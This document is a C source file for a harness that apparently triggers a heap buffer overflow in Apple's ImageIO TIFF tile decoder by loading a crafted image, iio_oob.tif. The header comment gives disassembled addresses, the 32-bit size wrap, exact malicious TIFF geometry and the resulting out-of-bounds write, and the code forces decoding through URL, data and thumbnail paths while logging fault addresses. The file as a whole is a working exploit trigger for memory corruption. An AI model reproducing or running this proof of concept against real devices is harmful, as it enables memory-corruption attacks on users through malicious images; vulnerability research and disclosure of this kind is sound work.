//
//  imgprobe.c - ImageIO TIFF tile-decode trigger (C core)
//
//  See imgprobe.h for the contract. Public SDK only, no private headers,
//  no Objective-C: ImageIO / CoreGraphics / CoreFoundation are reached with
//  dlopen + dlsym on public framework paths and public symbol names.
//
//  ==========================================================================
//  WHAT IS BEING TRIGGERED  (static evidence: notes/raw/imageio_audit_notes.txt)
//  ==========================================================================
//  ImageIO 27.0.1 (24A446), uuid 997ff3008bc936c7842468ae6743e952
//  __TEXT vmaddr 0x1878b3000, __text 0x1878b4f58+0x5035b4
//
//  TIFFReadPlugin::decodeImageImp (0x1879533f0) picks a decode mode from the
//  plugin object; the mode-4 branch is TIFFReadPlugin::decodeTileChunky:
//
//      0x187d9a3d4  decodeTileChunky entry
//      0x187d9a408  bl TIFFTileSize            -> x26 = tile size (64-bit, checked)
//      0x187d9a434  bl malloc(x26)             -> buffer1 (raw tile)
//      0x187d9a444  cols = (tileWidth + imageWidth - 1) / tileWidth
//      0x187d9a450  mul w21, cols, tileRowSize            <== 32-bit, no check
//      0x187d9a454  mul w25, w21, tileLength              <== 3 factors, 32-bit
//      0x187d9a464  bl malloc(w25)             -> buffer2 (composite)
//      0x187d9a5bc  cmp x2,x8 / ccmp x2,x9 / b.hi  -> guard: rowSize > end-cur
//      0x187d9a5d0  bl memcpy(cur2, cur1, tileRowSize)    <== OOB heap write
//      0x187d9a5dc  cur2 += cols*tileRowSize
//      0x187d9a5ec  loop over min(tileLength, imagelength - y) rows
//
//  The buffer2 guard compares against (end2 - cur2) as an UNSIGNED quantity;
//  once cur2 > end2 the subtraction wraps to ~2^64 and the guard always passes,
//  so every subsequent row is memcpy'd past the allocation with no error.
//
//  Geometry carried by the shipped artifact iio_oob.tif:
//      ImageWidth 200000, ImageLength 16, BitsPerSample 8, SamplesPerPixel 1,
//      PlanarConfig 1 (chunky -> mode 4), TileWidth 16, TileLength 21488,
//      12500 tiles, tileRowSize 16, stride cols*tileRowSize = 200000.
//      product64 = 12500*16*21488 = 4,297,600,000 = 0x1_0028_2C00
//      malloc(w25) = prod & 0xFFFFFFFF = 2,632,704 = 0x282C00
//      => 16 whole tiles fit; tile 14 writes [2,800,000, 2,800,256),
//         167,552 bytes past the end of the allocation.
//
//  WHY BOTH ROUTES / BOTH STAGES ARE TRIED
//      * URL vs Data: different entries (CFURL ingestion vs CFData ingestion).
//        A "no crash" on one says nothing about the other.
//      * image-at-index-0 vs thumbnail: the thumbnail path re-enters the tile
//        reader with its own downsample state, and EXIF/IFD1 embedded
//        thumbnails reach decodeTileChunky through the same call, so it is a
//        second, independent reach of the same mul/memcpy pair.
//      * lazy decode: CGImageSourceCreateImageAtIndex often returns a CGImage
//        whose pixels are decoded later, at draw/copy time. The stages
//        therefore force the decode with CGDataProviderCopyData before
//        reporting success - otherwise "created an image" would be a false
//        positive.
//
//  A failure to crash does NOT disprove the static finding: it only shows the
//  32-bit wrap did not land on a device-guard-visible region for this build,
//  page size, allocator zone or tiling order.
//
#include "imgprobe.h"

#include <stdio.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <dlfcn.h>
#include <mach-o/dyld.h>
#include <mach-o/loader.h>

/* -----------------------------------------------------------------------------
 * ImageIO / CoreFoundation bases used for the on-device address report.
 * These are the values from the 27.0.1 (24A446) dyld-cache extraction; on any
 * other build the slide/uuid report below tells you to re-derive them.
 * -------------------------------------------------------------------------- */
#define IIO_TEXT_VMADDR   0x1878b3000ULL   /* __TEXT vmaddr                     */
#define IIO_DECODE_TILE   0x187d9a3d4ULL   /* decodeTileChunky                  */
#define IIO_COPY_END      0x187d9a5e0ULL   /* last insn of the copy loop        */
#define IIO_OFF_TILE      0x4e73d4ULL      /* 0x187d9a3d4 - __TEXT vmaddr       */
#define IIO_OFF_END       0x4e75e0ULL      /* 0x187d9a5e0 - __TEXT vmaddr       */
#define IIO_UUID_KNOWN    "997ff3008bc936c7842468ae6743e952"

#define IP_UTF8           0x08000100u      /* kCFStringEncodingUTF8             */
#define IP_POSIX_STYLE    0L               /* kCFURLPOSIXPathStyle              */
#define IP_NUM_SINT32     3                /* kCFNumberSInt32Type               */
#define IP_THUMB_PX       1024

/* --------------------------------------------------------------- logging --- */

/* One growing, bounded text log. Never writes past `cap`. */
typedef struct {
    char  *buf;
    size_t cap;
    size_t len;
} iplog;

static void iplog_init(iplog *L, char *buf, size_t cap)
{
    L->buf = buf;
    L->cap = cap;
    L->len = 0;
    if (buf && cap) buf[0] = 0;
}

static void iplog_puts(iplog *L, const char *fmt, ...)
{
    if (!L->buf || L->cap == 0 || L->len + 1 >= L->cap) return;
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(L->buf + L->len, L->cap - L->len - 1, fmt, ap);
    va_end(ap);
    if (n <= 0) return;
    size_t add = (size_t)n;
    if (add > L->cap - L->len - 1) add = L->cap - L->len - 1;
    L->len += add;
    L->buf[L->len] = 0;
}

/* ---- crash journal: an append-only file in tmp, fsync'd per line ---------- */

static char g_step_path[1024];

static const char *ip_tmp_dir(void)
{
    const char *t = getenv("TMPDIR");
    if (t && t[0]) return t;
    return "/tmp";
}

/* join without producing "//" (TMPDIR on iOS ends with a slash) */
static void ip_join(char *dst, size_t cap, const char *dir, const char *leaf)
{
    size_t d = dir ? strlen(dir) : 0;
    while (d > 1 && dir[d - 1] == '/') d--;
    snprintf(dst, cap, "%.*s/%s", (int)d, dir ? dir : "", leaf);
}

const char *ip_step_log_path(void)
{
    if (g_step_path[0] == 0) {
        ip_join(g_step_path, sizeof g_step_path, ip_tmp_dir(), "imgprobe_steps.log");
    }
    return g_step_path;
}

static void ip_journal(const char *line, size_t n)
{
    if (!line || n == 0) return;
    int fd = open(ip_step_log_path(), O_WRONLY | O_CREAT | O_APPEND, 0600);
    if (fd < 0) return;
    ssize_t w = write(fd, line, n);
    (void)w;
    fsync(fd);
    close(fd);
}

/* Append a line to the caller's log AND to the durable journal.
 * Called immediately BEFORE every decode/malloc/memcpy-carrying call, so the
 * last journal line after a crash names the stage the process died in. */
static void ip_step(iplog *L, const char *fmt, ...)
{
    char line[1024];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(line, sizeof line - 2, fmt, ap);
    va_end(ap);
    if (n < 0) return;
    if ((size_t)n > sizeof line - 2) n = (int)(sizeof line - 2);
    line[n] = '\n';
    line[n + 1] = 0;
    iplog_puts(L, "%s", line);
    ip_journal(line, (size_t)n + 1);
}

/* --------------------------------------------------- CF / CG symbol table --- */

typedef const void *cfref;          /* CFTypeRef / CFURLRef / CGImageSourceRef */

struct ip_api {
    void *iio;                      /* ImageIO handle (may stay NULL)        */
    int   missing;                  /* count of symbols that did not resolve */

    /* CoreFoundation */
    cfref (*CFStringCreateWithCString)(cfref, const char *, uint32_t);
    unsigned char (*CFStringGetCString)(cfref, char *, long, uint32_t);
    cfref (*CFURLCreateWithFileSystemPath)(cfref, cfref, long, unsigned char);
    cfref (*CFURLCopyFileSystemPath)(cfref, long);
    cfref (*CFURLCopyLastPathComponent)(cfref);
    cfref (*CFDataCreate)(cfref, const unsigned char *, long);
    const unsigned char *(*CFDataGetBytePtr)(cfref);
    long  (*CFDataGetLength)(cfref);
    cfref (*CFDictionaryCreate)(cfref, const void **, const void **, long,
                                const void *, const void *);
    cfref (*CFNumberCreate)(cfref, long, const void *);
    void  (*CFRelease)(cfref);
    cfref (*CFBundleGetMainBundle)(void);
    cfref (*CFBundleCopyResourceURL)(cfref, cfref, cfref, cfref);
    void *kCFTypeDictionaryKeyCallBacks;
    void *kCFTypeDictionaryValueCallBacks;
    cfref *kCFBooleanTrue;

    /* ImageIO */
    cfref (*CGImageSourceCreateWithURL)(cfref, cfref);
    cfref (*CGImageSourceCreateWithData)(cfref, cfref);
    cfref (*CGImageSourceCreateImageAtIndex)(cfref, size_t, cfref);
    cfref (*CGImageSourceCreateThumbnailAtIndex)(cfref, size_t, cfref);
    long  (*CGImageSourceGetCount)(cfref);
    int   (*CGImageSourceGetStatus)(cfref);
    cfref (*CGImageSourceGetType)(cfref);
    cfref *kCGImageSourceCreateThumbnailFromImageAlways;
    cfref *kCGImageSourceThumbnailMaxPixelSize;

    /* CoreGraphics (already loaded by any UIKit app) */
    size_t (*CGImageGetWidth)(cfref);
    size_t (*CGImageGetHeight)(cfref);
    cfref  (*CGImageGetDataProvider)(cfref);
    cfref  (*CGDataProviderCopyData)(cfref);
    void   (*CGImageRelease)(cfref);
};

static struct ip_api g_api;
static int  g_loaded;               /* 0 = not tried, 1 = ok, -1 = failed  */

#define IP_BIND(h, field, name)                                            \
    do {                                                                   \
        void *_ip_s = ip_sym((h), (name));                                 \
        if (_ip_s) { memcpy(&g_api.field, &_ip_s, sizeof(g_api.field)); }    \
        else { g_api.missing++; }                                          \
    } while (0)

static void *ip_sym(void *h, const char *name)
{
    void *p = NULL;
    if (h) p = dlsym(h, name);
    if (!p) p = dlsym(RTLD_DEFAULT, name);   /* already-mapped images     */
    return p;
}

/* CF string globals (kCFBooleanTrue, kCGImageSource*) are exported as
 * variables; dlsym returns their address, so one deref is needed. */
static cfref ip_cfglobal(cfref *slot)
{
    if (!slot) return NULL;
    return *slot;
}

static cfref ip_cfstr(const char *s)
{
    if (!g_api.CFStringCreateWithCString) return NULL;
    return g_api.CFStringCreateWithCString(NULL, s, IP_UTF8);
}

/* Resolve everything once. Returns 0 when the required subset is present. */
static int ip_load(void)
{
    if (g_loaded) return g_loaded > 0 ? 0 : -1;

    memset(&g_api, 0, sizeof g_api);

    g_api.iio = dlopen("/System/Library/Frameworks/ImageIO.framework/ImageIO",
                       RTLD_NOW | RTLD_LOCAL);
    void *h = g_api.iio;                /* NULL is fine: RTLD_DEFAULT retry  */

    /* CoreFoundation */
    IP_BIND(h, CFStringCreateWithCString,          "CFStringCreateWithCString");
    IP_BIND(h, CFStringGetCString,                 "CFStringGetCString");
    IP_BIND(h, CFURLCreateWithFileSystemPath,      "CFURLCreateWithFileSystemPath");
    IP_BIND(h, CFURLCopyFileSystemPath,            "CFURLCopyFileSystemPath");
    IP_BIND(h, CFURLCopyLastPathComponent,         "CFURLCopyLastPathComponent");
    IP_BIND(h, CFDataCreate,                       "CFDataCreate");
    IP_BIND(h, CFDataGetBytePtr,                   "CFDataGetBytePtr");
    IP_BIND(h, CFDataGetLength,                    "CFDataGetLength");
    IP_BIND(h, CFDictionaryCreate,                 "CFDictionaryCreate");
    IP_BIND(h, CFNumberCreate,                     "CFNumberCreate");
    IP_BIND(h, CFRelease,                          "CFRelease");
    IP_BIND(h, CFBundleGetMainBundle,              "CFBundleGetMainBundle");
    IP_BIND(h, CFBundleCopyResourceURL,            "CFBundleCopyResourceURL");
    IP_BIND(h, kCFTypeDictionaryKeyCallBacks,      "kCFTypeDictionaryKeyCallBacks");
    IP_BIND(h, kCFTypeDictionaryValueCallBacks,    "kCFTypeDictionaryValueCallBacks");
    IP_BIND(h, kCFBooleanTrue,                     "kCFBooleanTrue");

    /* ImageIO */
    IP_BIND(h, CGImageSourceCreateWithURL,              "CGImageSourceCreateWithURL");
    IP_BIND(h, CGImageSourceCreateWithData,             "CGImageSourceCreateWithData");
    IP_BIND(h, CGImageSourceCreateImageAtIndex,         "CGImageSourceCreateImageAtIndex");
    IP_BIND(h, CGImageSourceCreateThumbnailAtIndex,     "CGImageSourceCreateThumbnailAtIndex");
    IP_BIND(h, CGImageSourceGetCount,                   "CGImageSourceGetCount");
    IP_BIND(h, CGImageSourceGetStatus,                  "CGImageSourceGetStatus");
    IP_BIND(h, CGImageSourceGetType,                    "CGImageSourceGetType");
    IP_BIND(h, kCGImageSourceCreateThumbnailFromImageAlways,
                 "kCGImageSourceCreateThumbnailFromImageAlways");
    IP_BIND(h, kCGImageSourceThumbnailMaxPixelSize,
                 "kCGImageSourceThumbnailMaxPixelSize");

    /* CoreGraphics */
    IP_BIND(h, CGImageGetWidth,          "CGImageGetWidth");
    IP_BIND(h, CGImageGetHeight,         "CGImageGetHeight");
    IP_BIND(h, CGImageGetDataProvider,   "CGImageGetDataProvider");
    IP_BIND(h, CGDataProviderCopyData,   "CGDataProviderCopyData");
    IP_BIND(h, CGImageRelease,           "CGImageRelease");

    /* required subset */
    int bad = 0;
    if (!g_api.CFStringCreateWithCString)      bad++;
    if (!g_api.CFURLCreateWithFileSystemPath)  bad++;
    if (!g_api.CFDataCreate)                   bad++;
    if (!g_api.CFRelease)                      bad++;
    if (!g_api.CGImageSourceCreateWithURL)     bad++;
    if (!g_api.CGImageSourceCreateWithData)    bad++;
    if (!g_api.CGImageSourceCreateImageAtIndex) bad++;
    if (!g_api.CGImageRelease)                 bad++;

    g_loaded = bad ? -1 : 1;
    return g_loaded > 0 ? 0 : -1;
}

/* Which of the required symbols are absent, for the environment report. */
static void ip_report_missing(iplog *L)
{
#define IP_CHK(field, name)                                                \
    if (!g_api.field) iplog_puts(L, "  MISSING %s\n", (name))
    IP_CHK(CFStringCreateWithCString,      "CFStringCreateWithCString");
    IP_CHK(CFURLCreateWithFileSystemPath,  "CFURLCreateWithFileSystemPath");
    IP_CHK(CFDataCreate,                   "CFDataCreate");
    IP_CHK(CFRelease,                      "CFRelease");
    IP_CHK(CGImageSourceCreateWithURL,      "CGImageSourceCreateWithURL");
    IP_CHK(CGImageSourceCreateWithData,     "CGImageSourceCreateWithData");
    IP_CHK(CGImageSourceCreateImageAtIndex, "CGImageSourceCreateImageAtIndex");
    IP_CHK(CGImageSourceCreateThumbnailAtIndex, "CGImageSourceCreateThumbnailAtIndex");
    IP_CHK(CGImageGetDataProvider,          "CGImageGetDataProvider");
    IP_CHK(CGDataProviderCopyData,          "CGDataProviderCopyData");
    IP_CHK(CGImageRelease,                  "CGImageRelease");
#undef IP_CHK
}

/* ------------------------------------------------------ ImageIO build info --- */

static int ip_imageio_info(uintptr_t *slide_out, char *uuid_out, size_t uuid_len,
                           char *name_out, size_t name_len, uintptr_t *hdr_out)
{
    uint32_t n = _dyld_image_count();
    for (uint32_t i = 0; i < n; i++) {
        const char *nm = _dyld_get_image_name(i);
        if (!nm || !strstr(nm, "ImageIO.framework/ImageIO")) continue;

        const struct mach_header *mh = _dyld_get_image_header(i);
        if (!mh) continue;

        const struct mach_header_64 *m64 = (const struct mach_header_64 *)mh;
        if (m64->magic != MH_MAGIC_64) continue;

        const uint8_t *p   = (const uint8_t *)m64 + sizeof(struct mach_header_64);
        const uint8_t *end = p + m64->sizeofcmds;
        char uuid[33] = "none";

        while (p + sizeof(struct load_command) <= end) {
            const struct load_command *lc = (const struct load_command *)p;
            if (lc->cmdsize < sizeof(struct load_command)) break;
            if ((const uint8_t *)lc + lc->cmdsize > end) break;
            if (lc->cmd == LC_UUID && lc->cmdsize >= sizeof(struct uuid_command)) {
                const struct uuid_command *uc = (const struct uuid_command *)lc;
                static const char hex[] = "0123456789abcdef";
                for (int k = 0; k < 16; k++) {
                    uuid[2 * k]     = hex[(uc->uuid[k] >> 4) & 0xF];
                    uuid[2 * k + 1] = hex[uc->uuid[k] & 0xF];
                }
                uuid[32] = 0;
            }
            p += lc->cmdsize;
        }

        if (slide_out) *slide_out = (uintptr_t)_dyld_get_image_vmaddr_slide(i);
        if (hdr_out)   *hdr_out   = (uintptr_t)mh;
        if (uuid_out && uuid_len) snprintf(uuid_out, uuid_len, "%s", uuid);
        if (name_out && name_len) snprintf(name_out, name_len, "%s", nm);
        return 0;
    }
    return -1;
}

int ip_env(char *log, size_t loglen)
{
    iplog L;
    iplog_init(&L, log, loglen);

    iplog_puts(&L, "---- imgprobe environment ----\n");
    iplog_puts(&L, "tmpdir        : %s\n", ip_tmp_dir());
    iplog_puts(&L, "step journal  : %s\n", ip_step_log_path());
    iplog_puts(&L, "ImageIO handle: %p (dlopen %s)\n", g_api.iio,
               g_api.iio ? "ok" : "FAILED - falling back to RTLD_DEFAULT");

    if (ip_load() != 0) {
        iplog_puts(&L, "REQUIRED SYMBOLS MISSING:\n");
        ip_report_missing(&L);
        iplog_puts(&L, "=> ImageIO route not usable on this build.\n");
        return IP_ERR_SYMBOLS;
    }

    uintptr_t slide = 0, hdr = 0;
    char uuid[40] = "none", name[512] = "not-found";
    if (ip_imageio_info(&slide, uuid, sizeof uuid, name, sizeof name, &hdr) != 0) {
        iplog_puts(&L, "ImageIO image : NOT FOUND in dyld image list\n");
        iplog_puts(&L, "=> decodeTileChunky address unknown; re-derive from the\n");
        iplog_puts(&L, "   on-device ImageIO binary before reading any .ips.\n");
        return IP_ERR_SYMBOLS;
    }

    uint64_t base = (uint64_t)slide + IIO_TEXT_VMADDR;
    uint64_t dec  = (uint64_t)slide + IIO_DECODE_TILE;
    uint64_t dend = (uint64_t)slide + IIO_COPY_END;

    iplog_puts(&L, "ImageIO image : %s\n", name);
    iplog_puts(&L, "uuid          : %s%s\n", uuid,
               strcmp(uuid, IIO_UUID_KNOWN) == 0 ? "  (matches audited build)"
                                                 : "  (DIFFERENT build - offsets shift, re-derive)");
    iplog_puts(&L, "slide         : 0x%llx\n", (unsigned long long)slide);
    iplog_puts(&L, "__TEXT base   : 0x%llx (header at 0x%llx%s)\n",
               (unsigned long long)base, (unsigned long long)hdr,
               ((uintptr_t)base == hdr) ? ", consistent" : ", INCONSISTENT");
    iplog_puts(&L, "decodeTileChunky (mode 4) runtime : 0x%llx\n",
               (unsigned long long)dec);
    iplog_puts(&L, "copy-loop end                     : 0x%llx\n",
               (unsigned long long)dend);
    iplog_puts(&L, "expected fault window             : 0x%llx .. 0x%llx\n",
               (unsigned long long)dec, (unsigned long long)dend);
    iplog_puts(&L, "expected .ips imageOffset         : 0x%llx .. 0x%llx\n",
               (unsigned long long)IIO_OFF_TILE, (unsigned long long)IIO_OFF_END);
    return IP_OK;
}

/* ------------------------------------------------------------- decode core --- */

/* Build the thumbnail options dictionary:
 *   kCGImageSourceCreateThumbnailFromImageAlways = true
 *   kCGImageSourceThumbnailMaxPixelSize          = 1024
 * Returns NULL if any piece is unavailable (then the caller skips the stage). */
static cfref ip_thumb_options(iplog *L)
{
    if (!g_api.CFDictionaryCreate || !g_api.CFNumberCreate ||
        !g_api.kCFTypeDictionaryKeyCallBacks || !g_api.kCFTypeDictionaryValueCallBacks ||
        !g_api.kCFBooleanTrue || !g_api.kCGImageSourceCreateThumbnailFromImageAlways ||
        !g_api.kCGImageSourceThumbnailMaxPixelSize) {
        ip_step(L, "  thumb options unavailable (missing CF/ImageIO symbols) - stage B skipped");
        return NULL;
    }

    int32_t px = IP_THUMB_PX;
    cfref num = g_api.CFNumberCreate(NULL, IP_NUM_SINT32, &px);
    cfref always = ip_cfglobal(g_api.kCFBooleanTrue);
    if (!num || !always) {
        if (num) g_api.CFRelease(num);
        ip_step(L, "  thumb options: CFNumberCreate/CFBoolean failed - stage B skipped");
        return NULL;
    }

    const void *keys[2];
    const void *vals[2];
    keys[0] = ip_cfglobal(g_api.kCGImageSourceCreateThumbnailFromImageAlways);
    keys[1] = ip_cfglobal(g_api.kCGImageSourceThumbnailMaxPixelSize);
    vals[0] = always;
    vals[1] = num;

    cfref dict = NULL;
    if (keys[0] && keys[1]) {
        dict = g_api.CFDictionaryCreate(NULL, keys, vals, 2,
                                       g_api.kCFTypeDictionaryKeyCallBacks,
                                       g_api.kCFTypeDictionaryValueCallBacks);
    }
    g_api.CFRelease(num);
    if (!dict) ip_step(L, "  thumb options: CFDictionaryCreate = NULL - stage B skipped");
    return dict;
}

/* Force the pixel decode of `img` and report the flattened size.
 * CGImageSourceCreateImageAtIndex may hand back a lazily decoded image, so
 * copying the data provider is what actually runs the decoder. */
static int ip_force_decode(cfref img, const char *tag, iplog *L)
{
    if (!g_api.CGImageGetDataProvider || !g_api.CGDataProviderCopyData) {
        ip_step(L, "[%s] provider API missing - decode not forced", tag);
        return IP_ERR_SYMBOLS;
    }
    size_t w = g_api.CGImageGetWidth ? g_api.CGImageGetWidth(img) : 0;
    size_t h = g_api.CGImageGetHeight ? g_api.CGImageGetHeight(img) : 0;
    ip_step(L, "[%s] image %zux%zu - forcing decode (CGDataProviderCopyData)", tag, w, h);

    cfref prov = g_api.CGImageGetDataProvider(img);
    if (!prov) {
        ip_step(L, "[%s] CGImageGetDataProvider = NULL", tag);
        return IP_ERR_DECODE;
    }
    cfref data = g_api.CGDataProviderCopyData(prov);
    if (!data) {
        ip_step(L, "[%s] CGDataProviderCopyData = NULL (decoder declined)", tag);
        return IP_ERR_DECODE;
    }
    long n = g_api.CFDataGetLength ? g_api.CFDataGetLength(data) : -1;
    ip_step(L, "[%s] decode returned, flattened = %ld bytes", tag, n);
    g_api.CFRelease(data);
    return IP_OK;
}

/* Both stages against an already-open image source. */
static int ip_decode_source(cfref src, const char *tag, iplog *L)
{
    int rc = IP_ERR_DECODE;
    long count = g_api.CGImageSourceGetCount ? g_api.CGImageSourceGetCount(src) : -1;
    int  status = g_api.CGImageSourceGetStatus ? g_api.CGImageSourceGetStatus(src) : -999;
    ip_step(L, "[%s] source=0x%llx status=%d count=%ld",
            tag, (unsigned long long)(uintptr_t)src, status, count);

    /* ---- stage A: full image at index 0 -------------------------------- */
    ip_step(L, "[%s] stage A: CGImageSourceCreateImageAtIndex(src, 0, NULL)", tag);
    cfref img = g_api.CGImageSourceCreateImageAtIndex(src, 0, NULL);
    if (!img) {
        ip_step(L, "[%s] stage A: NULL (index 0 not decodable / refused)", tag);
    } else {
        if (ip_force_decode(img, tag, L) == IP_OK) rc = IP_OK;
        else ip_step(L, "[%s] stage A: image created but decode did not complete", tag);
        g_api.CGImageRelease(img);
    }

    /* ---- stage B: thumbnail (independent decode entry) ------------------ */
    cfref opts = ip_thumb_options(L);
    ip_step(L, "[%s] stage B: CGImageSourceCreateThumbnailAtIndex(src, 0, {fromImageAlways, max=1024})", tag);
    cfref th = g_api.CGImageSourceCreateThumbnailAtIndex ? 
               g_api.CGImageSourceCreateThumbnailAtIndex(src, 0, opts) : NULL;
    if (!th) {
        ip_step(L, "[%s] stage B: NULL", tag);
    } else {
        if (ip_force_decode(th, tag, L) == IP_OK) rc = IP_OK;
        g_api.CGImageRelease(th);
    }
    if (opts) g_api.CFRelease(opts);

    if (rc == IP_OK) ip_step(L, "[%s] RESULT: decode completed normally (no crash)", tag);
    else             ip_step(L, "[%s] RESULT: no image produced (rc=%d)", tag, rc);
    return rc;
}

/* ------------------------------------------------------------------ entry --- */

int ip_try_file(const char *path, char *log, size_t loglen)
{
    iplog L;
    iplog_init(&L, log, loglen);

    ip_step(&L, "==== ip_try_file ====");
    if (!path || path[0] == 0) {
        ip_step(&L, "empty path");
        return IP_ERR_ARGS;
    }
    if (ip_load() != 0) {
        ip_step(&L, "ImageIO/CF required symbols missing - cannot probe");
        return IP_ERR_SYMBOLS;
    }

    struct stat st;
    int have = (stat(path, &st) == 0);
    ip_step(&L, "path=%s exists=%d size=%lld", path, have,
            have ? (long long)st.st_size : -1LL);
    if (!have) {
        ip_step(&L, "stat failed: errno=%d (%s)", errno, strerror(errno));
        return IP_ERR_IO;
    }

    cfref s = ip_cfstr(path);
    if (!s) { ip_step(&L, "CFStringCreateWithCString = NULL"); return IP_ERR_ARGS; }
    ip_step(&L, "CGImageSourceCreateWithURL(...)");
    cfref url = g_api.CFURLCreateWithFileSystemPath(NULL, s, IP_POSIX_STYLE, 0);
    g_api.CFRelease(s);
    if (!url) { ip_step(&L, "CFURLCreateWithFileSystemPath = NULL"); return IP_ERR_ARGS; }

    cfref src = g_api.CGImageSourceCreateWithURL(url, NULL);
    g_api.CFRelease(url);
    if (!src) { ip_step(&L, "CGImageSourceCreateWithURL = NULL (type not claimed)"); return IP_ERR_SOURCE; }

    int rc = ip_decode_source(src, "url", &L);
    g_api.CFRelease(src);
    ip_step(&L, "==== ip_try_file done rc=%d ====", rc);
    return rc;
}

int ip_try_data(const void *bytes, size_t len, char *log, size_t loglen)
{
    iplog L;
    iplog_init(&L, log, loglen);

    ip_step(&L, "==== ip_try_data ====");
    if (!bytes || len == 0) {
        ip_step(&L, "empty buffer");
        return IP_ERR_ARGS;
    }
    if (ip_load() != 0) {
        ip_step(&L, "ImageIO/CF required symbols missing - cannot probe");
        return IP_ERR_SYMBOLS;
    }
    ip_step(&L, "bytes=%zu  CFDataCreate(copy)", len);

    cfref data = g_api.CFDataCreate(NULL, (const unsigned char *)bytes, (long)len);
    if (!data) { ip_step(&L, "CFDataCreate = NULL"); return IP_ERR_ARGS; }

    ip_step(&L, "CGImageSourceCreateWithData(...)");
    cfref src = g_api.CGImageSourceCreateWithData(data, NULL);
    if (!src) {
        ip_step(&L, "CGImageSourceCreateWithData = NULL (type not claimed)");
        g_api.CFRelease(data);
        return IP_ERR_SOURCE;
    }

    int rc = ip_decode_source(src, "data", &L);
    g_api.CFRelease(src);
    g_api.CFRelease(data);
    ip_step(&L, "==== ip_try_data done rc=%d ====", rc);
    return rc;
}

/* ------------------------------------------------------- bundle -> tmp copy --- */

static const char *ip_leaf(const char *p)
{
    const char *slash = strrchr(p, '/');
    return slash ? slash + 1 : p;
}

int ip_copy_resource_to_tmp(const char *name, char *out, size_t outlen)
{
    if (!out || outlen < 8) return IP_ERR_ARGS;
    out[0] = 0;
    if (!name || name[0] == 0) return IP_ERR_ARGS;
    if (ip_load() != 0) return IP_ERR_SYMBOLS;
    if (!g_api.CFBundleGetMainBundle || !g_api.CFBundleCopyResourceURL ||
        !g_api.CFURLCopyFileSystemPath || !g_api.CFStringGetCString ||
        !g_api.CFRelease) {
        return IP_ERR_SYMBOLS;
    }

    /* split "iio_oob.tif" -> base "iio_oob", ext "tif" */
    char base[256];
    char ext[32];
    snprintf(base, sizeof base, "%s", ip_leaf(name));
    char *dot = strrchr(base, '.');
    if (dot && dot != base) {
        snprintf(ext, sizeof ext, "%s", dot + 1);
        *dot = 0;
    } else {
        snprintf(ext, sizeof ext, "tif");
    }

    cfref bstr = ip_cfstr(base);
    cfref estr = ip_cfstr(ext);
    cfref rdir = ip_cfstr("Resources");
    if (!bstr || !estr) {
        if (bstr) g_api.CFRelease(bstr);
        if (estr) g_api.CFRelease(estr);
        if (rdir) g_api.CFRelease(rdir);
        return IP_ERR_SYMBOLS;
    }

    cfref bundle = g_api.CFBundleGetMainBundle();
    /* flat bundle root first, then a Resources/ folder reference */
    cfref url = g_api.CFBundleCopyResourceURL(bundle, bstr, estr, NULL);
    if (!url && rdir) url = g_api.CFBundleCopyResourceURL(bundle, bstr, estr, rdir);
    if (!url) url = g_api.CFBundleCopyResourceURL(bundle, bstr, NULL, NULL); /* ext as part of name */
    g_api.CFRelease(bstr);
    g_api.CFRelease(estr);
    if (rdir) g_api.CFRelease(rdir);

    if (!url) {
        iplog fn;
        char tmp[512];
        iplog_init(&fn, tmp, sizeof tmp);
        ip_step(&fn, "CFBundleCopyResourceURL(%s.%s) = NULL - is the file in Copy Bundle Resources?", base, ext);
        if (out && outlen) snprintf(out, outlen, "%s", tmp);
        return IP_ERR_RESOURCE;
    }

    cfref pstr = g_api.CFURLCopyFileSystemPath(url, IP_POSIX_STYLE);
    g_api.CFRelease(url);
    char src[4096];
    src[0] = 0;
    if (!pstr || !g_api.CFStringGetCString(pstr, src, (long)sizeof src, IP_UTF8)) {
        if (pstr) g_api.CFRelease(pstr);
        return IP_ERR_RESOURCE;
    }
    g_api.CFRelease(pstr);

    char dst[4096];
    ip_join(dst, sizeof dst, ip_tmp_dir(), ip_leaf(name));
    if (dst[0] == 0) return IP_ERR_ARGS;

    /* copy */
    struct stat sst;
    if (stat(src, &sst) != 0 || sst.st_size <= 0) return IP_ERR_IO;

    FILE *in = fopen(src, "rb");
    if (!in) return IP_ERR_IO;
    FILE *of = fopen(dst, "wb");
    if (!of) { fclose(in); return IP_ERR_IO; }

    size_t cap = 1 << 16;
    unsigned char *buf = (unsigned char *)malloc(cap);
    if (!buf) { fclose(in); fclose(of); return IP_ERR_COPY; }

    long long total = 0;
    for (;;) {
        size_t got = fread(buf, 1, cap, in);
        if (got == 0) break;
        if (fwrite(buf, 1, got, of) != got) { free(buf); fclose(in); fclose(of); return IP_ERR_COPY; }
        total += (long long)got;
    }
    int rd_err = ferror(in);
    free(buf);
    fclose(in);
    fflush(of);
    fsync(fileno(of));
    fclose(of);

    if (rd_err || total != (long long)sst.st_size) return IP_ERR_COPY;

    struct stat dst_st;
    if (stat(dst, &dst_st) != 0 || dst_st.st_size != sst.st_size) return IP_ERR_COPY;

    snprintf(out, outlen, "%s", dst);

    iplog L;
    char tmp2[512];
    iplog_init(&L, tmp2, sizeof tmp2);
    ip_step(&L, "copied %s -> %s (%lld bytes)", src, dst, total);
    return IP_OK;
}
